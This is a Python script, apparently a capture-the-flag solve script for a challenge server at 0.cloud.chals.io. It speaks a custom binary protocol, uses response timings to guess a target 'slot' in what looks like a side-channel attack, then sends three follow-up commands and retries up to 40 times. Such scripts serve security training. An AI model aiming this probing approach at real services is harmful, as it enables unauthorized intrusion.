import socket
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "0.cloud.chals.io"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 14759


class Handoff:
    def __init__(self):
        self.sock = socket.create_connection((HOST, PORT), timeout=6)
        self.file = self.sock.makefile("rb")
        self.seq = 0
        if not self.file.readline().startswith(b"HANDOFF"):
            raise ConnectionError("busy")
        self.file.readline()

    def cmd(self, op, payload=b""):
        header = struct.pack("<HHII", 1, op, self.seq, len(payload))
        self.sock.sendall(b"HOF2" + header + payload)
        self.seq += 1
        reply = self.file.read(16)
        if len(reply) < 16:
            raise ConnectionError("closed")
        length = struct.unpack("<I", reply[12:])[0]
        body = self.file.read(length)
        return struct.unpack("<H", body[:2])[0], body[2:]


def find_slot(c):
    hits = [0] * 8
    for _ in range(3):
        reply = c.cmd(2, struct.pack("<H", 64))[1]
        times = struct.unpack("<512I", reply[2:])
        for i, t in enumerate(times):
            if t < 170:
                hits[i % 8] += 1
    print("hits", hits)
    return hits.index(max(hits)) if any(hits) else None


def attempt():
    c = Handoff()
    if c.cmd(1)[1] != b"MAP_READY":
        return False
    slot = find_slot(c)
    if slot is None:
        return False
    for op in (3, 4, 5):
        status, msg = c.cmd(op, bytes([slot]))
        print(op, status, msg)
        if status:
            return False
    return True


for _ in range(40):
    try:
        if attempt():
            break
    except OSError:
        pass
    time.sleep(0.3)
